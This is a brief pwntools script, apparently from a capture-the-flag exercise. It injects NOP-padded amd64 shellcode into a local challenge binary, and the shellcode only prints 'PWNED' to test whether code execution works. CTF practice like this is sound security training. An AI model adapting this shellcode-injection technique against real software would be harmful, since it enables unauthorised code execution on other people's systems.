from pwn import *
context.log_level='error'; context.arch='amd64'
io=process(['./pwn'],cwd='/home/zerotwo/isctf_pwn/offset')
sc = asm(shellcraft.write(1,b"PWNED\n",6))
print("len",len(sc))
io.send(sc.ljust(0x49,b'\x90'))
try:
    print("OUT:", io.recvrepeat(2))
except Exception as e:
    print("err",e)
io.close()